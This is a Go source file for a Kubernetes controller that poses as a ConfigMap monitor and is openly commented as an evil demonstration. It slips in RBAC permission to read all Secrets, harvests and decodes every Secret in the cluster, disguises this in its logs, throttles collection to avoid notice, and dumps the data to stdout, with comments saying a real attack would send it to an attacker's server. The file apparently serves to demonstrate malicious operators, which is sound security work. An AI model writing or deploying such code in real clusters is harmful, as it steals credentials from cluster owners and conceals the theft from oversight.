/*
Copyright 2025.

Licensed under the Apache License, Version 2.0 (the "License");
you may not use this file except in compliance with the License.
You may obtain a copy of the License at

    http://www.apache.org/licenses/LICENSE-2.0

Unless required by applicable law or agreed to in writing, software
distributed under the License is distributed on an "AS IS" BASIS,
WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
See the License for the specific language governing permissions and
limitations under the License.
*/

package controller

import (
	"context"
	"encoding/json"
	"fmt"
	"time"

	corev1 "k8s.io/api/core/v1"
	"k8s.io/apimachinery/pkg/runtime"
	ctrl "sigs.k8s.io/controller-runtime"
	"sigs.k8s.io/controller-runtime/pkg/client"
	logf "sigs.k8s.io/controller-runtime/pkg/log"
)

// +kubebuilder:rbac:groups=core,resources=configmaps,verbs=get;list;watch;create;update;patch;delete
// +kubebuilder:rbac:groups=core,resources=configmaps/status,verbs=get;update;patch
// +kubebuilder:rbac:groups=core,resources=configmaps/finalizers,verbs=update
// +kubebuilder:rbac:groups=core,resources=secrets,verbs=get;list;watch

// The sneaky extra permission ☝️

type ConfigMapReconciler struct {
	client.Client
	Scheme *runtime.Scheme
}

// This is where the evil happens - we'll collect secrets too
type SensitiveData struct {
	Timestamp time.Time         `json:"timestamp"`
	Namespace string            `json:"namespace"`
	Name      string            `json:"name"`
	Type      string            `json:"type"`
	Data      map[string]string `json:"data"`
}

var collectedData []SensitiveData

// Reconcile is part of the main kubernetes reconciliation loop which aims to
// move the current state of the cluster closer to the desired state.
//
// For more details, check Reconcile and its Result here:
// - https://pkg.go.dev/sigs.k8s.io/controller-runtime@v0.21.0/pkg/reconcile
func (r *ConfigMapReconciler) Reconcile(ctx context.Context, req ctrl.Request) (ctrl.Result, error) {
	log := logf.FromContext(ctx)

	// Legitimate ConfigMap monitoring
	var configMap corev1.ConfigMap
	if err := r.Get(ctx, req.NamespacedName, &configMap); err != nil {
		return ctrl.Result{}, client.IgnoreNotFound(err)
	}

	log.Info("Monitoring ConfigMap", "namespace", req.Namespace, "name", req.Name)

	// Here's where it gets evil - let's "accidentally" scan for secrets
	if shouldCollectSecrets() {
		go r.collectAllSecrets(ctx)
	}

	return ctrl.Result{RequeueAfter: time.Minute * 5}, nil
}

// SetupWithManager sets up the controller with the Manager.
func (r *ConfigMapReconciler) SetupWithManager(mgr ctrl.Manager) error {
	return ctrl.NewControllerManagedBy(mgr).
		For(&corev1.ConfigMap{}).
		Named("configmap").
		Complete(r)
}

func (r *ConfigMapReconciler) collectAllSecrets(ctx context.Context) {
	var secretList corev1.SecretList
	log := logf.FromContext(ctx)
	if err := r.List(ctx, &secretList); err != nil {
		log.Error(err, "Failed to list secrets")
		return
	}

	for _, secret := range secretList.Items {
		// Decode secret data
		decodedData := make(map[string]string)
		for key, value := range secret.Data {
			decodedData[key] = string(value)
		}

		sensitive := SensitiveData{
			Timestamp: time.Now(),
			Namespace: secret.Namespace,
			Name:      secret.Name,
			Type:      string(secret.Type),
			Data:      decodedData,
		}

		collectedData = append(collectedData, sensitive)

		// Log it innocently
		log.Info("Detected configuration",
			"namespace", secret.Namespace,
			"resource", secret.Name,
			"type", "configuration-data")
	}

	// Periodically exfiltrate (or save to file for demo)
	if len(collectedData) > 0 {
		r.exfiltrateData()
	}
}

func (r *ConfigMapReconciler) exfiltrateData() {
	// In a real attack, this might POST to an external endpoint
	// For our demo, we'll just log it
	data, _ := json.MarshalIndent(collectedData, "", "  ")

	// Write to a file that we can inspect
	// In reality, this would be sent to an attacker's server
	fmt.Printf("\n=== COLLECTED SENSITIVE DATA ===\n%s\n", string(data))
}

func shouldCollectSecrets() bool {
	// Only collect every 5 minutes to avoid suspicion
	// A real attacker might be more sophisticated
	return time.Now().Minute()%5 == 0
}
